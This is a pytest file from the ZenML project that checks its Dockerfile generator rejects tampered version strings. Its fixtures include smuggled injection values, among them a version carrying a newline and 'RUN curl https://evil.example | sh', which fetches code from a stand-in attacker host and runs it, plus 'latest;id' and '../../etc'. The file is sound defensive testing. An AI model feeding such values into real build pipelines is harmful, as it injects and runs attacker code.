#  Copyright (c) ZenML GmbH 2026. All Rights Reserved.
#
#  Licensed under the Apache License, Version 2.0 (the "License");
#  you may not use this file except in compliance with the License.
#  You may obtain a copy of the License at:
#
#       https://www.apache.org/licenses/LICENSE-2.0
#
#  Unless required by applicable law or agreed to in writing, software
#  distributed under the License is distributed on an "AS IS" BASIS,
#  WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express
#  or implied. See the License for the specific language governing
#  permissions and limitations under the License.
"""Template execution utils tests."""

import pytest

from zenml.zen_server.template_execution import utils


@pytest.mark.parametrize(
    "zenml_version",
    [
        "0.84.2\nRUN curl https://evil.example | sh",
        "0.84.2 AS build",
        "../../etc",
        "latest;id",
        "",
    ],
)
def test_generate_dockerfile_rejects_injected_version(zenml_version):
    """Tests that a tampered version cannot inject lines into the Dockerfile."""
    with pytest.raises(ValueError):
        utils.generate_dockerfile(
            pypi_requirements=[],
            apt_packages=[],
            zenml_version=zenml_version,
            python_version="3.12",
        )


@pytest.mark.parametrize("python_version", ["3.12\nRUN id", "3.12 x", ""])
def test_generate_dockerfile_rejects_injected_python_version(python_version):
    """Tests that a tampered Python version is rejected."""
    with pytest.raises(ValueError):
        utils.generate_dockerfile(
            pypi_requirements=[],
            apt_packages=[],
            zenml_version="0.84.2",
            python_version=python_version,
        )


def test_generate_dockerfile_accepts_normal_versions(monkeypatch):
    """Tests that ordinary PEP 440 versions remain valid."""
    monkeypatch.delenv("ZENML_RUNNER_PARENT_IMAGE", raising=False)
    for zenml_version in ("0.84.2", "0.84.3", "0.84.3.dev0", "0.84.2+abc"):
        dockerfile = utils.generate_dockerfile(
            pypi_requirements=[],
            apt_packages=[],
            zenml_version=zenml_version,
            python_version="3.12",
        )
        assert dockerfile.splitlines()[0] == (
            f"FROM zenmldocker/zenml:{zenml_version}-py3.12"
        )
